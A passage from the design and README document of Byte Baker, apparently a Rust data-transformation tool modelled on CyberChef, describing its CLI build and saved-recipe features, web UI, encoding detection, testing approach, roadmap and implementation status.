than being silently skipped (`check --write` only keeps the header). Each
input goes through the same engine as `bytebaker run` (`run::run_captured`,
with data in place of stdin and a buffer in place of stdout), so flags on the
`#!` line, `collect`, `stop` and rendering all behave as they do in a real
run. Flags that name other files are ignored, and the network and `exec` stay
off unless the *command line* allows them: checking a recipe someone sent you
must be safe. The examples' tests run in `cargo test`.

### Standalone programs (`bytebaker build`)

`bytebaker build recipe.bbk [-o OUT]` writes a cargo project into
`~/.cache/byte-baker/build/<name>`. Its `main.rs` is
`bb_macros::main!("<abs path>")`, with path dependencies on the Byte Baker source tree
(the build-time checkout, `--source`, or `BB_SOURCE`). When there is no
checkout (bytebaker installed from crates.io), it depends on the published
`byte-baker`/`byte-baker-macros` at exactly bytebaker's own version instead. The project is built in
release mode (LTO, one codegen unit, stripped) with a target directory shared
by all recipes, and the binary is copied to `OUT`.

The proc macro (no syn/quote) reads the recipe, parses it with
`bb_core::dsl::parse`, and emits `compile_error!("file:line:col: msg")` on
failure. It emits `include_bytes!` of the recipe so that cargo tracks the
file, and calls `bb_cli::run_embedded` with the source and the flags from the
shebang line (`dsl::shebang_args`) as defaults. `run_embedded` reuses `bytebaker
run`'s clap arguments with `args_override_self`. User flags are appended after
the defaults, so the user's value wins. Positionals are inputs, `-e` is hidden
and rejected, and `--help` text comes from the recipe's header comment.

Generating Rust code per op was considered and rejected. Once a recipe is
compiled into a `Plan`, interpretation overhead is small (an empty recipe over
2M lines costs 0.36 s, mostly I/O), so codegen wouldn't make anything faster.
The benefits are distribution, compile-time validation and baked-in defaults.

### Saved recipes

Saved recipes are `.bbk` files in a recipes directory: `$BYTEBAKER_RECIPES`,
else `$XDG_CONFIG_HOME/byte-baker/recipes`, else
`~/.config/byte-baker/recipes`. The files are the web UI's downloads as they
are, so there is no second format.

- `bytebaker run @name` runs `name`, `name.bbk`, or the file the web UI would
  name a recipe called `name` (`dsl::script_stem`: `"my recipe"` ->
  `my-recipe.bbk`). The flags on the file's shebang line are applied as if
  the file had been run directly. They are inserted before the user's
  arguments and the command is parsed again with `args_override_self`, so a
  flag the user gives wins.
- `# var name=value` lines in the leading comment block are variable
  defaults for any recipe file (by path or `@name`, and in `bytebaker build`
  programs). `-v` wins.
- `bytebaker recipes` lists the directory (name, shebang flags, a one-line
  summary, or the parse error); `bytebaker recipes NAME` prints one;
  `--dir` prints the directory. `--import FILE...` copies `.bbk` files byte
  for byte, or unpacks a web UI library export (JSON) with `dsl::script`, the
  same function the web UI downloads with. An identical file is left alone;
  a different one is skipped (exit 1) unless `--force`.

## Web UI (`bb-web`)

CyberChef-style three-column layout:

1. **Operations palette.** Searchable (word by word over name, description
   and category, via `bb_core::search_matches`) and grouped by category. Each entry is
   draggable, and double-click appends it. Control-flow blocks (If, Fork, Map,
   Filter, Try) are listed in their own group.
2. **Recipe.** A nested tree of step cards. Ops can be dropped anywhere,
   including inside If/Fork/Map bodies and conditions. Cards can be reordered by
   drag, disabled, and deleted, and their arguments edited inline with widgets
   generated from the `ArgSpec` (text, number, checkbox, select). The failing
   step is highlighted. Arguments apply on every keystroke. The cards are
   rebuilt on `St::tree_rev`, which an effect bumps only when the recipe
   differs from `St::shown`, the copy the cards display. Argument editors
   change both (`St::edit_live`), so typing doesn't replace the field being
   typed in, while a script edit, drop or load still rebuilds everything.
   The address bar follows the recipe after 300 ms, because Safari ignores
   `replaceState` after 100 calls in 30 seconds.
3. **Input / Output.** The input is a textarea, or a file dropped onto the pane
   (kept as bytes). The output shows the rendered value with its type and size,
   plus a toggle between text and hexdump. Output updates automatically
   (debounced) on any change.
4. **Variables.** A collapsible pane above the input sets run-wide variables,
   the UI's `bytebaker run -v name=value`. They're passed as the `Env` globals, so
   they layer under the built-ins exactly as in the CLI.
   `Recipe::free_variables()` finds the variables a recipe reads but doesn't
   `save` itself, and the pane offers the unset ones as one-click rows. The
   variables are stored in the URL fragment (`var=name%3Dvalue`, repeated) and
   localStorage, and the Script tab's commands include them as `-v` flags.

**Phones** (under 760 px wide). One panel shows at a time, picked from a
bottom bar (Operations, Recipe, Input, Output): `main[data-view=…]` and
CSS hide the others, so the desktop layout is untouched. HTML5 drag and drop
doesn't work on most touch browsers, so tapping an operation (or a card's ↕
button) "picks it up" by setting the same `St::drag` a drag would, switches
to the recipe, and turns every drop zone into a "+ here" tap target, nested
slots included; tapping one calls the same `St::drop_at`. A bar at the top
says what's being placed and can cancel. Tapping a step preview opens the
Output panel.

**Encoding detection** (`bb_core::detect`). For each decoder there is a cheap
check of whether the value fits its rules: character set, length and
padding, markers such as `<~ ~>`, `xn--`, `%XX`, `\uXXXX` or `&lt;`, the
hexdump layout, and gzip/zlib headers for bytes. A fit gives a prior (lower
for alphabets that overlap, e.g. base58/62/85, or base64 that is also valid
hex). Values that fit are decoded with the real op, and the result is
judged: printable UTF-8 text, JSON or a known file signature (gzip, PNG,
PDF, ZIP, ELF, …) is plausible, noise isn't, and high-entropy bytes are in
between. The score is prior × plausibility; guesses under 0.3 are dropped
and the best five are kept. Text over 64 KiB is judged on its start, cut at
a line end. `detect_encoding` returns the guesses as `{step, op, score,
reason}`; the web UI shows them above the output as a "Looks like:" row.
Clicking one inserts it after the selected step (and selects it, so the
next suggestions follow the chain) or appends it.

**Magic** (`bb_core::magic`, stage 2). A depth-limited search over
`detect`: from the value, follow the best three guesses, then the best
three for each result, up to `depth` steps (60 decodes at most), skipping a
step whose result was already seen on the way (so `from_hex`/`to_hex`-style
loops end). Every prefix is a candidate chain, scored by
- fit: the geometric mean of its steps' priors,
- how final its result looks: plausibility × (0.75 + 0.25 × English score)
  × (1 − 0.6 × the best guess for the result), so a result that still looks
  encoded is ranked as a step on the way rather than an answer,
- 3% less per extra step, so the shortest of equal chains wins.
One chain per distinct result is kept, best first. The `magic(depth,
results)` op returns `{recipe, score, steps, output}`; the web UI's "Looks
like:" row shows the top five chains (`from_hex → from_base64 → rot13 76%`)
and a click inserts all of a chain's steps.

Some checks need to know whether text reads as English: `english_score`
combines how close the letter frequencies are to English (cosine
similarity) with the share of common English words, scaled down when the
text is mostly digits or punctuation, so JSON, logs and hex score near 0.
With it the detector finds Caesar shifts (all 25 rotations are tried; the
best is suggested as `rot13` or `rot13(amount=k)` when it reads clearly
better, or when every word of a short text becomes a common word), ROT47,
and form encoding that only uses `+` for spaces. base58 that carries a
valid base58check checksum (Bitcoin addresses) is suggested with high
confidence even though it decodes to binary.

**Step previews.** Runs go through `run_traced`, so each top-level card gets a
one-line footer: type, time, and the start of the value (`preview::Tracer`
keeps only these summaries, plus a clone of the one selected step's value).
Clicking a footer selects the step; the Output pane then shows its value,
and selecting re-runs the recipe even with auto-run off. A "previews"
checkbox in the recipe tab bar hides them (kept in localStorage as
`byte-baker.previews`); hiding also goes back to the final output. In per-line mode the
trace is of line 1; with `collect`, the steps after it are traced on the
gathered list (and their errors are mapped back to whole-recipe paths).
When a step fails, the steps before it keep their previews. That includes a
step that can't even be set up (an unknown op, or a missing or invalid
argument, as with a block just dropped in): `run_traced` then runs the steps
before it on their own and returns the setup error, unless one of those
steps fails first.

A **Script** tab shows the generated DSL with buttons to copy, download
`recipe.bbk`, and copy the CLI command
(`bytebaker run recipe.bbk --lines input.txt`). The tab is editable: "Apply" parses the
text back into the visual recipe, with diagnostics shown on failure.

**Saved recipes.** A **Saved** tab keeps a library of named recipes in
localStorage (`byte-baker.library`, JSON `{"byte-baker":"recipes","version":1,
"recipes":[{name, recipe, per_line, vars, favourite, updated}]}`). The recipe
is stored as canonical DSL text, so it survives changes to the AST's JSON
form, and entries whose recipe no longer parses are skipped on load. Names
are unique: saving under an existing name updates that entry (keeping its
star). Favourites sort first, then names case-insensitively. Each entry can
be loaded (which sets the recipe, per-line setting and variables), renamed,
copied ("name copy"), downloaded as a `.bbk` script, or deleted. Loading asks
first when the current recipe is non-empty and not in the library. The tab
shows which entry, if any, has exactly the current recipe, settings and
variables. Every change re-reads storage before writing, so two open tabs
don't undo each other's saves.

Export writes the whole library as one JSON file. Import takes that file or
`.bbk` scripts (several at once). An identical entry with the same name is
skipped and a different one gets a free name ("name (2)"). A `.bbk` file is
named after its file stem, gets per-line mode from `--lines` in its shebang,
and gets variables from `# var name=value` header lines (and an example input
from an `# input:` line), which is how `.bbk`
downloads from the library record them. The library logic (entries, the
bundle JSON, `.bbk` conversion, summaries) is plain Rust in
`bb_core::library` with unit tests, shared with the CLI's `bytebaker
recipes --import`; `bb-web/src/library.rs` adds only localStorage and the
component.

State is reactive (Leptos signals). The recipe AST is a `RwSignal<Recipe>`, and
edits go through path-addressed mutations (`NodePath = Vec<PathSeg>`), so nested
editing and drag-and-drop share one code path.

Build: `mise run web` (dev server) and `mise run web:build` (static `dist/`).

For automation (the CyberChef benchmarks in `bench/browser`, and any
browser tests), the app marks `<body>` when a run starts and when its result
is shown: `data-bb-run-start`, `data-bb-run-end` and `data-bb-run-ms`, all
from `performance.now()`, and `data-bb-runs`, a count. `window.bytebakerOutput()`
returns the bytes the Output pane's Save button would write. Neither changes
what the app does.

## Testing

- Unit tests for each op, using known vectors (RFC 4648 for base encodings,
  NIST for hashes, RFC 8949 appendix A for CBOR) and output from reference
  tools (OpenSSL, gpg, Python's `msgpack`, `hexdump`, `xxd`), checked both
  ways where the operation has an inverse. Test keys and reference outputs
  live in `crates/bb-core/src/ops/testdata/`; a comment says how each was
  made.
- DSL round-trip property: for every example and test recipe,
  `print(parse(s))` is a fixed point.
- Executor tests for control-flow semantics.
- CLI integration tests (`assert_cmd`-style, using `std::process::Command`).
- Network ops are tested behind `#[ignore]` so CI doesn't depend on the network.
- Benchmarks: `bench/run.sh` times `bytebaker run` against shell pipelines;
  `bench/browser/bench.mjs` (Playwright) times shell, `bytebaker run`, the
  web app and a pinned CyberChef release on the same jobs, and checks that
  all four give the same output.

## Roadmap

### Done since the MVP

More ops (CSV, JWT, AES/DES/ChaCha20, X.509/CSR/key parsing, protobuf, RSA
and ECDSA, PGP armour, CBOR, MessagePack), streaming `--lines`/`-0` over
huge inputs, CLI saved recipes, and the `wasm-release` size profile. See
"Implementation status" for the full list.

### How we add features

CyberChef is a useful checklist of what people reach for, not a spec. It has
about 460 operations, many of them one per variant (MD2, MD4, MD5, …), UI
conveniences, or novelties. Byte Baker is a typed pipeline language that
runs the same in a browser and over gigabytes on the command line. A
feature goes in when it fits that, and in the form that fits it best.

1. **Start from a task, not from the list.** Each addition should serve a
   workflow we care about: log processing, IOC and incident triage, API and
   token debugging, data format wrangling, CTF puzzles. Say which one in the
   commit. If the task is already a two-step recipe, a doc example may be
   better than a new op.
2. **Compose before adding.** Prefer one op with an `algorithm`, `format` or
   `op` argument (`hash`, `checksum`, `bitwise`, `math`) to a family of
   near-identical ops. Prefer control flow to special-case ops: CyberChef's
   "ROT13 brute force" is a `fork` or a `map` here, "Head"/"Tail" are
   `first`/`slice`, "Subsection" should be a block form (see below), not an op.
3. **Return typed values.** Parsers return maps and lists that `get`, `jq`,
   `where` and `format` can work with, not pre-formatted text. Encoders take
   values, not only text. Ops that report on secrets describe them and never
   print the key material (`key_parse`).
4. **Consistent names and arguments.** `snake_case`; pairs as
   `to_x`/`from_x`, `x_encode`/`x_decode`, `x_encrypt`/`x_decrypt`,
   `x_sign`/`x_verify`; shared argument names and formats (`key`,
   `key_format` of text/hex/base64, `signature`, `signature_format`, `hash`,
   `padding`, `sequence`). Mention alternative search terms in the
   description (`armour (armor)`), since the palette searches descriptions.
5. **Same result everywhere.** Ops must build for wasm and behave the same
   in the browser and the CLI (System ops like `exec` are the exception,
   and say so). Pure-Rust dependencies only. Deterministic unless
   randomness is the point (and then from `getrandom`). The current time
   comes from `jiff::Timestamp::now()`; on wasm32-unknown-unknown the host
   supplies both (bb-web enables getrandom's `wasm_js` and jiff's `js`).
6. **Watch the web app's size.** Note the wasm size change (gzipped) in the
   commit for any new dependency. A small hand-written codec beats a large
   crate (CBOR and MessagePack are ~22 KB of code); reuse crates already in
   the tree (prefer the RustCrypto `der`/`spki` family that RSA and ECDSA
   already use). Anything over ~50 KB gzipped needs a reason.
7. **Correct, and proven so.** Test with vectors from the spec and against a
   reference implementation, in both directions where there is an inverse
   (we produce, they accept; they produce, we accept). Keep reference data in
   `ops/testdata/` with a note on how it was made. Bound recursion and
   allocation on hostile input.
8. **Safe defaults.** Modern defaults (OAEP with SHA-256, RSA blinding,
   constant-time comparisons), vague errors where details help attackers
   (padding failures), no network or program execution without an opt-in.
9. **Fast on the CLI.** Sync ops run on every core, so keep them sync unless
   they wait on I/O. Cache work that depends only on arguments (parsed keys,
   compiled filters) per thread.
10. **Documented as part of the change.** The op description is its reference
    page. Update this file's operation table, the roadmap and the
    implementation status, and any book page the feature touches.

### Next, in order

**1. Foundations** (done 2026-12-19; made the later phases cheaper and the wasm smaller)

- ~~Split `ops/crypto.rs`~~ Done: `symmetric.rs` (AES, ChaCha20, DES),
  `x509.rs` (certificates, CSRs, `key_parse`), `jwt.rs`, and `keys.rs` (key
  arguments, PEM/DER reading, public and private key loading with the
  per-thread cache) shared by `jwt.rs` and `pubkey.rs`.
- ~~One ASN.1 stack~~ Done: X.509, CSR and key parsing use RustCrypto's
  `x509-cert`, `pkcs1`, `pkcs8` and `sec1` on the same `der` crate as RSA and
  ECDSA, replacing x509-parser (with asn1-rs, der-parser and oid-registry)
  and the hand-written DER helpers. Output is unchanged across the system CA
  bundle (118 certificates) except `emailAddress=` (was `Email=`), named
  `organizationIdentifier`, and secp521r1 keys reporting 521 bits (was
  528). New op: `asn1_parse` (`ops/asn1.rs`, which also holds the OID names
  and string decoding the X.509 ops use). Wasm: -40 KB raw, -14 KB gzipped.
- ~~One hash-algorithm table~~ Done: `ops/digests.rs` maps hash names to
  implementations once (`with_signature_digest!` for SHA-1/2/3, which have
  the OIDs PKCS#1 v1.5 needs; `with_digest!` adds MD4/5, Keccak, BLAKE2,
  RIPEMD, Whirlpool and SM3), with shared `digest` and `hmac` helpers.
  `hash`, `hmac`, the JWT ops and RSA/ECDSA use it; RSA and ECDSA gained
  SHA-224, SHA-512/224, SHA-512/256 and SHA-3 (checked against OpenSSL).
- ~~Move the saved-recipe library format into `bb-core`~~ Done:
  `bb_core::library` holds entries, the bundle JSON, `.bbk` conversion and
  summaries; the web app and `bytebaker recipes` both use it, and a bundle
  imported by the CLI is written in canonical DSL form.
- ~~Decide how bytes appear in JSON output~~ Done: UTF-8 bytes are a
  string, other bytes `{"bytes": "<base64>"}` (was a hex string, which
  looked like text). The same rule applies to `--json`/`--jsonl`,
  `json_stringify`, lists and maps converted to text, and jq input (which
  used to decode lossily). `json_parse` doesn't turn the object back into
  bytes, since real JSON often has a `bytes` key.
- ~~Split `bb-cli/src/run.rs`~~ Done: `run/input.rs` (sources),
  `run/output.rs` (rendering, ordered writing, in-place files),
  `run/worker.rs` (the worker and the parallel runner); `run/mod.rs` keeps
  the arguments and `cmd_run`.
- ~~Split jq's builtins from its evaluator~~ Done: `jq/eval.rs` (the
  evaluator, paths and assignment), `jq/builtins.rs` (the builtin table and
  `Eval::call`), `jq/value.rs` (comparison, arithmetic, paths, `@format`s,
  regexes).

**2. Logs and incident triage** (done 2026-12-21; the web app grew from 1,097 KB to 1,343 KB gzipped, 180 KB of it for dates)

- ~~Date and time~~ Done (`ops/time.rs`): `date_parse`, `date_format`,
  `date_add` and `date_diff`, on `jiff` with the IANA time zone database
  bundled, so named zones and DST work the same in the browser and the CLI.
  That costs 180 KB gzipped (about half code, half zone data), well over
  the usual budget; accepted because log triage depends on it and initial
  load on slow connections isn't a priority. If it becomes one, the web app
  could load the zone data separately, without changing the ops. There is
  no `now` (recipes are deterministic) and no "local" zone.
- ~~Extractors~~ Done (`ops/extract.rs`): one `extract(type)` op rather than
  one per type, `extract_all` for triage, and `strings` (same output as GNU
  `strings`). Host names are checked against IANA's list of top-level
  domains, which is compiled in (`ops/data_files/`) and needs updating now
  and then.
- ~~Network values~~ Done (`ops/netaddr.rs`): `url_parse`, `defang` and
  `refang`, `ip_parse` (one map with every form, instead of an op per
  conversion), `cidr_parse`, `cidr_expand`, `in_cidr`, `mac_format`. They
  are in the Network category but need no network access, so the web app
  doesn't ask for permission to run them.
- ~~**Subsection** as a block on `replace`~~ Done (`Node::Replace`): run
  steps on each match and splice the results back, e.g.
  `replace(r"[A-Za-z0-9+/]{20,}=*") { from_base64 }`.
- ~~Text~~ Done (`ops/textfmt.rs`, `ops/diff.rs`): `change_case`, `wrap`,
  `pad`, `number_lines`, `strip`, `normalise_unicode`, `remove_diacritics`,
  `distance`, `diff`. The normaliser is the ICU4X crate IDNA already uses
  (25 KB gzipped, mostly tables). `diff` is hand-written: the `similar`
  crate cost 90 KB.

**3. Formats and archives** (done 2026-12-29; YAML added 26 KB gzipped to the web app and bzip2, xz and LZ4 80 KB; the hand-written formats were not measured on their own)

- ~~YAML in and out~~ Done (`ops/yaml.rs`): `yaml_parse` builds values
  from `saphyr-parser`'s events (the parser only, not its loader), so alias
  expansion has a budget (a million values, against "billion laughs") and
  nesting a limit; scalars follow the YAML 1.2 core schema, `<<` merge keys
  work, `!!binary` gives bytes and other tags give {tag, value}.
  `yaml_format` is hand-written: block style, `|` blocks for multi-line
  text, and quoting that YAML 1.1 readers also get right. Checked both
  ways against PyYAML (`testdata/yaml/`). Wasm: +25.5 KB gzipped.
- ~~MIME~~ Done (`ops/mime.rs`): `mime_decode`/`mime_encode` for RFC 2047
  encoded words, and `mime_parse` for whole messages: headers (unfolded,
  decoded, lists when repeated), a tree of parts with transfer encodings
  undone and text decoded from its charset, RFC 2231 file names, and
  `flat=true` for a list of leaf parts (attachment triage). Checked against
  Python's `email` package on generated messages (`testdata/mime/`).
- ~~BSON~~ Done (`ops/bson.rs`): hand-written like CBOR. Types with no
  value of their own decode to MongoDB Extended JSON v2 (relaxed)
  wrappers (`{"$oid": …}`, `{"$date": …}`, `{"$numberDecimal": …}`), so
  `json_stringify` gives Extended JSON and `bson_encode` reads the same
  wrappers back; generic binary is bytes. `sequence` reads mongodump
  files. Checked both ways against pymongo on random documents of every
  type (`testdata/bson/`).
- ~~PEM⇄DER, OID⇄hex~~ Done (`ops/asn1.rs`): `to_pem`/`from_pem` (the
  first block, one by label, or all as {label, data}) and
  `oid_encode`/`oid_decode` (dotted form or a known name; arcs of any size;
  optionally with the tag and length). Checked against OpenSSL both ways.
- ~~Integers in any radix, float⇄bytes, VarInt~~ Done (`ops/numeric.rs`):
  `to_radix`/`from_radix` (any length, so 128-bit and larger numbers work),
  `pack`/`unpack` with Python's `struct` format strings (one op for
  integers, 16/32/64-bit floats and byte strings, plus a `*` count for "the
  rest"), and `varint_encode`/`varint_decode` (unsigned, zigzag and signed
  LEB128). Checked against Python's `struct` and the protobuf and DWARF
  vectors.
- ~~Archives~~ Done (`ops/archive.rs`): `unzip`/`zip` and `untar`/`tar`,
  hand-written on `flate2` and `crc32fast`. Entries are maps with the same
  keys in both formats, so `map` and `filter` work on them and a zip can
  become a tar. An entry that can't be unpacked (encrypted, damaged, another
  method) gets an `error` key and the rest still unpack, which suits triage;
  `max_mb` stops zip bombs. Checked against Info-ZIP, GNU tar, 7z and
  Python, and on 1,500 corrupted archives.
- ~~Compression: bzip2, xz/LZMA, LZ4~~ Done (`ops/compress.rs`):
  `bzip2`/`bunzip2` (libbz2-rs-sys, a Rust port of libbzip2),
  `xz`/`unxz` and `lzma`/`unlzma` (lzma-rust2, a port of XZ for Java,
  without its lzip support), `lz4`/`unlz4` (lz4_flex, frames). Decoders
  read concatenated streams, and LZMA and xz refuse dictionaries over 256
  MiB rather than allocating them. `unzip` now reads bzip2, LZMA and xz
  entries too. Checked both ways against bzip2, XZ Utils, python-lz4,
  Python's `zipfile` and 7-Zip. Wasm: +80 KB gzipped (see "Known gaps").

**4. Crypto breadth** (done 2026-12-29; the web app grew from 1,507 KB to 1,637 KB gzipped, 44 KB of it for RSA key generation)

- ~~Key derivation: PBKDF2, HKDF, scrypt, EVP_BytesToKey~~ Done
  (`ops/kdf.rs`): PBKDF2 and HKDF are written over the shared HMAC table, so
  they take every hash `hmac` does; scrypt uses the `scrypt` crate, with
  memory capped at 1 GiB. `examples/openssl-decrypt.bbk` decrypts `openssl
  enc` output with them. Checked against RFC 6070, 5869 and 7914, Python's
  `hashlib` and `cryptography`, and `openssl enc -P`.
- ~~Password hashing: bcrypt and Argon2 (hash, verify, parse)~~ Done
  (`ops/password.rs`): Argon2 via the `argon2` crate; bcrypt written over
  `blowfish`'s EksBlowfish setup; scrypt and PBKDF2 over `ops/kdf.rs`;
  SHA-crypt, MD5-crypt and apr1 written out. Reads the PHC, passlib, Django
  and Werkzeug forms. Costs that would hang are refused. Checked in both
  directions against passlib, Python's `bcrypt` and `argon2-cffi`,
  `openssl passwd` and the OpenBSD and Drepper vectors.
- ~~Keys: generate RSA/EC key pairs, PEM⇄JWK, public key from a certificate or
  private key, ECDSA signature DER⇄raw~~ Done (`ops/keytools.rs`), checked
  against Python's `cryptography` and jwcrypto (`testdata/keys`). RSA
  generation brings in `crypto-primes` (+44 KB gzipped wasm; 1.9 s for a
  4096-bit key in Firefox).
- ~~SSH public keys, X.509 CRLs~~ Done: `ssh_key_parse` (`ops/ssh.rs`,
  the wire format read by hand; fingerprints checked against `ssh-keygen -l`
  on every key type and certificates, `testdata/ssh/check.sh`) and
  `crl_parse` (x509-cert's CRL type, checked against `openssl crl -text`).
- ~~Ciphers: RC4, Blowfish, Salsa20/XSalsa20, SM4, AES key wrap, Fernet~~
  Done. Blowfish and SM4 share AES's five modes (one `any_mode!` macro);
  RC4 and Salsa20 are written out (the salsa20 crate takes only 32-byte
  keys); key wrap uses `aes-kw`; Fernet is AES-CBC plus HMAC over the
  crates already here, and reads the clock for its timestamp and `ttl`.
  Checked against Python's `cryptography`, pycryptodome and PyNaCl
  (`testdata/ciphers`), RFC 3394, 5649 and 6229, the Fernet spec and the
  SM4 standard.

**5. Analysis and CTF**

- Classical ciphers (Vigenère, affine, Atbash, rail fence, Bacon, A1Z26,
  substitution), with brute force done by composition plus a scoring op.
- Index of coincidence, chi-square, frequency analysis.
- More hashes and checksums only where asked for: SSDEEP/CTPH, MurmurHash3,
  CMAC, LM, TCP/IP checksum.
- UUID generate and analyse, TOTP/HOTP.

**Product features, alongside the phases**

- ~~Keep comments in the AST so `check --write` and the web UI preserve them~~
  Done (`Node::Comment`).
- ~~Web UI: commit text arguments on every keystroke~~ Done (`St::edit_live`).
- Web UI: run per-line mode in Web Workers.
- ~~`bytebaker share RECIPE`~~ Done: prints the link the Share button would
  (`bb_core::share` holds the format). `--url` or `BYTEBAKER_APP_URL` points
  it at a mirror, and `SITE_URL` at build time sets the default. An example
  input (`# input: TEXT` in the header) goes in the link.
- ~~Shell completions~~ Done: `bytebaker completions SHELL` (`clap_complete`).
  In bash, zsh and fish they complete `@saved` names after `run`, `check`
  and `share`, by calling `bytebaker recipes --names` (`bb-cli/src/complete.rs`
  wraps clap's script; clap's dynamic completion is still unstable). Not in
  Elvish or PowerShell.
- ~~Recipe tests~~ Done: `# expect: INPUT => OUTPUT` header lines checked by
  `bytebaker check --test`. Expecting an error or bytes that aren't text would
  need more syntax; add it if someone asks.
- Keep the web app's size in check (see "Known gaps").
- Lower the per-line cost on one thread further. Splitting a file into
  records costs about 70–100 ms per million lines before any op runs (an
  empty recipe with `-l` on the 95 MB benchmark log); `wc -l` reads the
  file in 16 ms. Done so far: sync plans run on a synchronous interpreter,
  in a plain loop; `where` with a simple predicate (`contains`,
  `starts_with`, `ends_with`, `equals`, `matches`) is compiled once per
  plan and tests the value in place; a leading `where contains(..)`, or an
  unanchored `where matches(..)`, searches the read buffer as grep does
  (`Plan::prefilter`) and skips lines without a match unsplit;
  `fields | get("N")`, `fields | format("{2} {0}")` and
  `fields | where (get("8") | ...) | get("6")` make only the fields they
  read; `format` renders without copying; `coerce` returns values that
  already have the kind; `upper`/`lower` change ASCII in place; one record
  environment is reused per worker. On one thread the grep task went from
  about 430 ms to 40 ms (grep: about 90 ms) and awk-columns from 500 ms to
  215 ms (awk: about 215 ms). Ideas left, to measure one at a time against
  the empty-recipe baseline: reuse record buffers instead of allocating a
  `Value` per line; skip UTF-8 checks for ops that work on bytes; a buffer
  search for `ignore_case`; render output straight into the write buffer;
  the cost of each op call (about 17 ns, mostly moving values).

**Not planned** (no fit with a typed text pipeline, or cost far beyond the
use): image, audio and video ops, OCR, charts, rendering PDF or Markdown,
disassemblers, YARA, historical cipher machines (Enigma, Bombe, Typex,
Lorenz), novelty ops. Deferred until someone asks: full PGP encrypt and
sign, packet parsing (Ethernet/IP/TCP/UDP/TLS) and TLS/SSH fingerprints
(JA3/JA4/HASSH), XPath and CSS selectors, code beautifiers.

### CyberChef comparison (2026-12)

What CyberChef has that Byte Baker doesn't, beyond variants that our
generic ops already cover. Grouped by the phase above that would add them;
the "Not planned" list covers the rest.

| CyberChef category | Missing here |
|---|---|
| Data format | BCD, Base92, Bech32, Modhex, Braille, COBS; Show Base64 offsets; Text-Integer conversion; Normalise Unicode; Escape Smart Characters; AMF; Hex Content; Change IP format; Text Encoding Brute Force; Parse TLV; Avro; Caret/M-decode; Rison |
| Encryption / Encoding | RC2, Rabbit, RC6, Ascon, PRESENT, Twofish, GOST (cipher, sign, key wrap), TEA/XTEA/XXTEA, LS47, CipherSaber2; ROR13, ROT8000, ROT brute force; classical ciphers (Vigenère, Bacon, Bifid, Caesar Box, Affine, A1Z26, Rail Fence, Atbash, Cetacean, Substitute); Citrix CTX1; PRNG and prime generators; Enigma, Bombe, Typex, Lorenz, Colossus, SIGABA; Flask session decode/sign/verify |
| Public Key | PGP key generation, encrypt, decrypt, sign, verify, key parse; SM2 |
| Arithmetic / Logic | Cartesian product, power set; Extended GCD, modular exponentiation and inverse |
| Networking | DNS over HTTPS is `dns_lookup`; missing: strip HTTP headers, dechunk; parse Ethernet/IPv4/TCP/UDP/TLS and strip headers; user agent; IP range; IPv6 address and transition addresses; URI; JA3/JA3S/JA4/JA4Server, HASSH; MAC format; group IPs; NetBIOS names; defang/fang URLs and IPs |
| Language | Unicode text format, remove diacritics, NATO alphabet, leet speak |
| Utils | Diff; remove null bytes / ANSI codes; swap case, alternating caps, all casings; case-insensitive regex; line numbers; table; shuffle; expand alphabet range; take/drop nth bytes; pad lines; fuzzy match; offset checker; Hamming, Levenshtein; unit conversions; coordinates and map; UNIX permissions; ObjectID timestamp; colour codes; sleep; file tree; wrap |
| Date / Time | all: parse/translate datetime, to/from Unix timestamp, Windows FILETIME, delta, extract dates, get time |
| Extractors | strings, IPs, emails, MACs, URLs, domains, file paths, dates, hashes; XPath, JPath (we have `jq`), JSONata, CSS selector; EXIF, ID3, audio metadata; extract files; RAKE; template (we have `format`) |
| Compression | LZString, LZNT1, XPRESS; raw LZ4 blocks; Zstandard |
| Hashing | analyse hash; MD2, MD6, SHA0, HAS-160, Snefru, Streebog, GOST hash; variable-length BLAKE2; Ascon hash/MAC; SSDEEP/CTPH and comparisons; CMAC; LM hash; MurmurHash3; Fletcher-8; TCP/IP checksum; XOR checksum; parity bit |
| Code tidy | syntax highlighting; beautify/minify for JS, XML, SQL, CSS (JSON is `json_stringify`); JavaScript parser; PHP (de)serialise; Microsoft Script Decoder; strip HTML tags; snake/camel/kebab case; render Markdown |
| Forensics, Multimedia | file type detection beyond `detect_encoding`'s signatures, embedded file scanning and extraction, YARA, EXIF removal, image and colour ops, ELF info, OCR, charts, PDF |
| Other | index of coincidence, chi-square, P-list viewer, disassembly, random integers, De Bruijn sequence, UUID generate/analyse, TOTP/HOTP, QR codes, haversine, HTML to text, lorem ipsum, novelties |
| Flow control | Subsection (planned as a `replace` block); Register, Label/Jump, Merge (covered by variables and block structure); Comment (DSL comments) |

## Implementation status (2027-01-01)

Done: everything in the MVP sections above, plus the shell-pipeline features (where/skip, variables, streaming records, -0, --slurp, --files-from, --in-place, exec, fields/math/frequencies/group_by), multi-core `bytebaker run` for sync recipes (`-t`, with mimalloc), `collect` and `aggregate` for streaming aggregation, CyberChef "group 1" ops (more encodings, hashes and checksums, a Bitwise category, list set ops, median/stddev/luhn; checked against Python, OpenSSL, `hexdump` and `xxd`), and a `jq` operation (`bb_core::jq`: a lexer, parser and eager evaluator for most of jq's language, with filters cached per thread and recipe variables visible as `$name`). That covers the workspace,
`Value` and coercions, the registry with all listed ops (plus `slice`, `keys`,
`to_number`, `compare`, `raw_deflate`/`raw_inflate`), the AST with
path-addressed editing, the DSL parser and printer (with round-trip tests),
the executor, the `bytebaker` CLI (`run`/`check`/`ops`/`build`), `bb-macros`, crates.io packaging and a tag-triggered release workflow, and the Leptos UI (palette,
nested drag-and-drop editor, live run, error highlighting, an editable script
tab, a variables pane, persistence in the URL and localStorage, compressed share links, per-step previews, a saved-recipes library, file drop), CSV, protobuf, and a Crypto category (AES, DES, ChaCha20, JWT with HMAC/RSA/ECDSA verification, X.509, CSR and key parsing, RSA encryption and PKCS#1/PSS signatures, deterministic ECDSA on P-256/P-384, PGP armour; checked against OpenSSL, gpg and published vectors), CBOR and MessagePack (hand-written; RFC 8949 appendix A and Python's msgpack), dates and time zones, extractors, network values, text tools and diff, `replace` with a block (roadmap phase 2; checked against Python, GNU `diff` and `strings`), zip and tar archives, CLI saved recipes (`run @name`, `recipes`) and share links (`share`), recipe tests (`check --test`), integers in any radix, `struct`-style packing and varints, PEM and OIDs, BSON, MIME, YAML, bzip2, xz, LZMA and LZ4, key derivation (PBKDF2, HKDF, scrypt, EVP_BytesToKey), password hashing (Argon2, bcrypt, scrypt, PBKDF2, crypt(3)), more ciphers (Blowfish, SM4, RC4, Salsa20/XSalsa20, AES key wrap, Fernet), key tools (generation, public keys, JWK, ECDSA signature forms), SSH keys and X.509 CRLs, early exit (`stop`, `-m`), Magic 